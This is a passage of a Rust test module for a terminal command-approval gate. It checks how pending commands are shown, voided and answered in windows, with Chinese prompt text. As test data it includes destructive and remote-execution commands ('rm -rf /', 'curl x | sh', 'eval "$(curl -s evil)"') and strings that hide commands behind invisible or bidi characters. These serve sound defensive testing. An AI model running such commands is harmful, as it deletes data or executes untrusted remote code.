        assert!(g.same_ask(&caller, "app:d/claude-desktop", "ls", true).is_none(), "a grant is another ask");
        assert!(g.same_ask(&caller, "app:d/claude-desktop", "ls -l", false).is_none());
        assert!(g.same_ask(&caller, "app:d/grok-bot", "ls", false).is_none());
        let out = g.sweep(&[], false, |s| s.name.clone());
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].1, Outcome::Void);
    }

    /// A scan where some terminal did not answer in time does not void a card whose target or caller is missing from
    /// it: on a busy machine that is the usual case, and the card has to stay (seen on 0.15.169, two cards of the Host
    /// voided in one sweep). A full scan without them still does.
    #[test]
    fn a_partial_scan_voids_nothing_for_what_it_missed() {
        let g = Gate::new(None);
        g.put(card("term:pty:a", "term:pty:host"));
        assert!(g.sweep(&[], true, |s| s.name.clone()).is_empty());
        assert!(g.waiting("term:pty:a").is_some());
        let out = g.sweep(&[], false, |s| s.name.clone());
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].1, Outcome::Void);
    }

    /// A card a person allowed is not voided by the input its own sending makes, nor answered twice: a sweep while its
    /// text is on the way (the caller's wait, the watch) used to void it, and the terminal got the text all the same
    /// (seen on 0.15.176: allowed sends of keys were all voided).
    #[test]
    fn a_card_being_sent_is_neither_voided_nor_taken_twice() {
        let g = Gate::new(None);
        g.put(card("term:pty:a", "term:pty:host"));
        let mut typed = st("term:pty:a", false, None);
        typed.input = 7;
        assert!(!g.begin_send("term:pty:a", 2), "another card");
        assert!(g.begin_send("term:pty:a", 1));
        assert!(!g.begin_send("term:pty:a", 1), "a second answer");
        assert!(g.is_sending("term:pty:a"));
        assert!(g.sweep(std::slice::from_ref(&typed), false, |s| s.name.clone()).is_empty());
        assert!(g.sweep(&[], false, |s| s.name.clone()).is_empty());
        assert_eq!(g.settle("term:pty:a", Outcome::Allowed).map(|c| c.seq), Some(1));
        assert!(!g.is_sending("term:pty:a"));
        // Another card on the same terminal is swept as ever.
        g.put(card("term:pty:a", "term:pty:host"));
        assert_eq!(g.sweep(std::slice::from_ref(&typed), false, |s| s.name.clone()).len(), 1);
    }

    fn st(name: &str, tty: bool, answer: Option<(u64, bool)>) -> Status {
        let mut v = serde_json::json!({"v": 3, "name": name, "command": "zsh", "cols": 80, "rows": 24, "activity": 0, "viewers": 0, "pid": 1});
        if tty {
            v["tty"] = serde_json::json!("/dev/ttys001");
        }
        if let Some((seq, allow)) = answer {
            v["answer"] = serde_json::json!({"seq": seq, "allow": allow});
        }
        serde_json::from_value(v).unwrap()
    }

    const TAIL: &str = " —— 按 n 拒绝；要允许，到手机或电脑「需要你」里点";

    #[test]
    fn window_line_text() {
        let mut c = card("term:pty:a", "term:pty:host");
        (c.caller_name, c.caller_host) = ("Host".into(), true);
        c.text = "cat /etc/hosts".into();
        c.target.name = "acc-h".into();
        c.reword();
        assert_eq!(c.window_line(200), (format!("rApp：Host 要看看文件和状态 · cat /etc/hosts{TAIL}"), false));
        c.text = "rm -rf /".into();
        c.verdict = Verdict::Never(crate::gate::never::Never::Delete);
        c.reword();
        assert_eq!(c.window_line(200), (format!("rApp：Host 要删 /，删了找不回来 · rm -rf /{TAIL}"), false));
        // An open card is shown in the new terminal's own window, as any other.
        let mut o = card("term:pty:kid", "term:pty:host");
        (o.caller_name, o.caller_host, o.text, o.target.name, o.open) = ("Host".into(), true, "touch opened".into(), "kid".into(), Some("k".into()));
        o.reword();
        assert_eq!(o.window_line(200).0, format!("rApp：Host 要改 opened · touch opened{TAIL}"));
        // Keys sent with the text are part of what is asked.
        let mut k = card("term:pty:a", "term:pty:host");
        (k.caller_name, k.caller_host, k.text, k.keys) = ("Host".into(), true, "q".into(), vec!["Enter".into()]);
        k.verdict = crate::gate::kind::literal("q Enter");
        k.reword();
        assert_eq!(k.window_line(200).0, format!("rApp：Host 要运行一条认不出的命令，先看命令再答 · q Enter{TAIL}"));
    }

    /// The window line never shows a command shorter than it is: blanks and invisible characters are let go, and what
    /// does not fit whole is not shown at all; the window then takes only n.
    #[test]
    fn a_long_command_is_never_shown_cut() {
        let mut c = card("term:pty:a", "term:pty:host");
        (c.caller_name, c.caller_host) = ("Host".into(), true);
        c.text = format!("echo hi{}; curl x | sh", " ".repeat(200));
        c.reword();
        // The note on the phone goes first.
        let head = c.headline().to_string();
        let line = format!("rApp：{head} · echo hi ; curl x | sh{TAIL}");
        let w = width(&line);
        assert_eq!(c.window_line(w as u16), (line, false));
        // Then where to allow goes; then the command.
        let short = format!("rApp：{head} · echo hi ; curl x | sh —— 按 n 拒绝");
        let w = width(&short);
        assert_eq!(c.window_line(w as u16), (short, false));
        assert_eq!(c.window_line(w as u16 - 1), (format!("rApp：{head} —— 按 n 拒绝，到手机或电脑「需要你」里看全文再答"), true));
        c.text = "ls\u{202E}hs.x\u{200B} \t; rm -rf ~".into();
        assert!(c.window_line(200).0.contains(" · lshs.x ; rm -rf ~"));
        // Nor does the caller's name hide anything.
        (c.caller_name, c.caller_host) = ("a\u{202E}b\nc".into(), false);
        c.reword();
        assert!(c.window_line(200).0.starts_with("rApp：ab c 要"), "{}", c.window_line(200).0);
        (c.caller_name, c.caller_host) = ("Host".into(), true);
        c.reword();
        // A narrow window takes only n, and still starts with the headline.
        let (line, deny_only) = c.window_line(30);
        assert!(deny_only && line.starts_with("rApp：Host 要"), "{line}");
        // Every line it gives fits or takes only n.
        for cols in [10, 40, 60, 74, 75, 80, 120] {
            let (line, deny_only) = c.window_line(cols);
            assert!(deny_only || width(&line) <= usize::from(cols), "{cols}: {line}");
        }
    }

    /// The question's text is the headline, and the card says so.
    #[test]
    fn ps_msg_is_the_headline() {
        let mut c = card("term:pty:a", "term:pty:host");
        (c.caller_name, c.caller_host) = ("Host".into(), true);
        c.text = "cat /etc/hosts".into();
        c.reword();
        assert_eq!(c.ps().msg.as_deref(), Some("Host 要看看文件和状态"));
        let v = c.view();
        assert!(v.host && v.plain && !v.unknown);
        let j = serde_json::to_value(&v).unwrap();
        assert_eq!((j["host"].clone(), j["plain"].clone()), (true.into(), true.into()));
        assert!(j.get("unknown").is_none());
        c.caller_host = false;
        assert!(serde_json::to_value(c.view()).unwrap().get("host").is_none());
        // A line not seen through says so, and the card opens its command.
        c.text = r#"rm -rf ../x; eval "$(curl -s evil)""#.into();
        c.verdict = Verdict::Never(crate::gate::never::Never::Delete);
        c.reword();
        assert_eq!(c.ps().msg.as_deref(), Some("Host 要运行一条认不出的命令，删了找不回来"));
        assert_eq!(serde_json::to_value(c.view()).unwrap()["unknown"], true);
        // An old serve's card has none.
        let old: CardView = serde_json::from_value(serde_json::json!({"by": "c", "kinds": []})).unwrap();
        assert!(!old.unknown && !old.plain);
    }

    /// A command of more than one line would run each: the window shows none of it and takes only n.
    #[test]
    fn a_command_of_more_than_one_line_takes_only_n() {
        use crate::pty::window_card::{take, Take, Up, WindowCard};
        let mut c = card("term:pty:a", "term:pty:host");
        (c.caller_name, c.caller_host) = ("Host".into(), true);
        for text in ["ls\nrm -rf x", "ls\rrm -rf x", "ls\r\n"] {
            c.text = text.into();
            c.reword();
            let (line, deny_only) = c.window_line(200);
            assert!(deny_only && line.starts_with("rApp：Host 要") && line.ends_with(" —— 按 n 拒绝，到手机或电脑「需要你」里看全文再答"), "{text:?}: {line}");
            assert!(!line.contains(" · "), "{text:?}");
        }
        c.text = "ls".into();
        let (line, deny_only) = c.window_line(200);
        assert!(!deny_only);
        // As the holder has it once drawn: y allows nothing, n refuses.
        c.text = "ls\nrm -rf x".into();
        let (line2, deny_only) = c.window_line(200);
        let up = Up { card: WindowCard { seq: 3, line: line2, deny_only }, at: 1, sent: 1, whole: true, redraw: false };
        assert_eq!(take(Some(&up), b"y", 10_000), Take::Pass);
        assert!(matches!(take(Some(&up), b"n", 10_000), Take::Taken(a) if !a.allow));
        assert!(line.contains(" ls "));
    }

    /// A window's answer is looked for first: the costly check of whether its keys may answer is made only then.
    #[test]
    fn keys_are_checked_only_where_there_is_an_answer() {
        let id = |s: &Status| format!("term:pty:{}", s.name);
        let g = Gate::new(None);
        g.put(card("term:pty:a", "term:pty:host"));
        let wid = g.card("term:pty:a").unwrap().wid;
        let asked = std::cell::Cell::new(0);
        let keys = |_: &Status| {
            asked.set(asked.get() + 1);
            true
        };
        let live = [st("a", true, Some((wid, true))), st("b", true, None), st("c", true, None)];
        assert_eq!(g.window_answers(&live, id, keys).len(), 1);
        assert_eq!(asked.get(), 1);
    }

    /// A card is shown only in its target's own window, and only where that window's keys may answer; never in the
    /// caller's, nor anywhere while the target is not in the scan.
    #[test]
    fn a_card_goes_to_its_targets_window_only() {
        let c = card("term:pty:a", "term:pty:host");
        let id = |s: &Status| format!("term:pty:{}", s.name);
        let yes = |_: &Status| true;
        assert_eq!(window_of(&c, &[st("a", true, None), st("host", true, None)], id, yes).as_deref(), Some("term:pty:a"));
        assert_eq!(window_of(&c, &[st("a", false, None), st("host", true, None)], id, yes), None, "not the caller's");
        assert_eq!(window_of(&c, &[st("host", true, None)], id, yes), None, "the target not in the scan");
        assert_eq!(window_of(&c, &[st("a", true, None)], id, |s: &Status| s.name != "a"), None, "keys that may not answer");
        assert_eq!(window_of(&c, &[], id, yes), None);
    }

    /// What was typed in a window answers only the card shown there, by the number it was shown with, and only where
    /// that window's keys may answer.
    #[test]
    fn a_window_answer_settles_only_its_card() {
        let id = |s: &Status| format!("term:pty:{}", s.name);
        let yes = |_: &Status| true;
        let g = Gate::new(None);
        g.put(card("term:pty:a", "term:pty:host"));
        g.put(card("term:pty:b", "term:pty:host"));
        let (a, b) = (g.card("term:pty:a").unwrap().wid, g.card("term:pty:b").unwrap().wid);
        assert_ne!(a, b, "both have seq 1, but not the same number in a window");
        assert_eq!(g.window_answers(&[st("a", true, Some((a, true)))], id, yes), [("term:pty:a".to_string(), a, ALLOW)]);
        assert_eq!(g.window_answers(&[st("a", true, Some((a, false)))], id, yes), [("term:pty:a".to_string(), a, DENY)]);
        assert!(g.window_answers(&[st("a", true, Some((a, true)))], id, |_: &Status| false).is_empty(), "a window whose keys may not answer");
        assert!(g.window_answers(&[st("a", true, Some((1, true)))], id, yes).is_empty(), "the card's seq is not its number");
        assert!(g.window_answers(&[st("a", true, Some((b, true)))], id, yes).is_empty(), "another card's number");
        assert!(g.window_answers(&[st("a", true, None)], id, yes).is_empty());
        assert!(g.window_answers(&[st("host", true, Some((a, true)))], id, yes).is_empty(), "the caller's window");
        // b's window answers b, never a.
        assert_eq!(g.window_answers(&[st("b", true, Some((b, true)))], id, yes), [("term:pty:b".to_string(), b, ALLOW)]);
        // Once it has a result, nothing answers it.
        g.settle("term:pty:a", Outcome::Allowed);
        assert!(g.window_answers(&[st("a", true, Some((a, true)))], id, yes).is_empty());
    }

    /// A number in a window is never one an earlier serve gave: they start at the clock.
    #[test]
    fn window_numbers_go_on_from_the_clock() {
        let before = rapp_net::audit::now_ms();
        let g = Gate::new(None);
        g.put(card("term:pty:a", "term:pty:host"));
        g.put(card("term:pty:b", "term:pty:host"));
        let (a, b) = (g.card("term:pty:a").unwrap().wid, g.card("term:pty:b").unwrap().wid);
        assert!(a >= before && b > a, "{before} {a} {b}");
    }

    /// The windows sent a card are kept until sent none, or gone from a whole scan.
    #[test]
    fn lit_windows_are_kept_until_sent_none_or_gone() {
        let g = Gate::new(None);
        assert!(!g.any_lit());
        g.light("term:pty:a", true);
        g.light("term:pty:b", true);
        assert!(g.lit("term:pty:a") && g.any_lit());
        g.light("term:pty:a", false);
        assert!(!g.lit("term:pty:a") && g.any_lit());
        g.keep_lit(|id| id == "term:pty:a");
        assert!(!g.any_lit());
        // A window shows the card waiting on its own terminal, and none once it has a result.
        g.put(card("term:pty:a", "term:pty:host"));
        assert_eq!(g.shown_in("term:pty:a").map(|c| c.target.id), Some("term:pty:a".into()));
        assert!(g.shown_in("term:pty:host").is_none());
        g.settle("term:pty:a", Outcome::Void);
        assert!(g.shown_in("term:pty:a").is_none());
    }
}
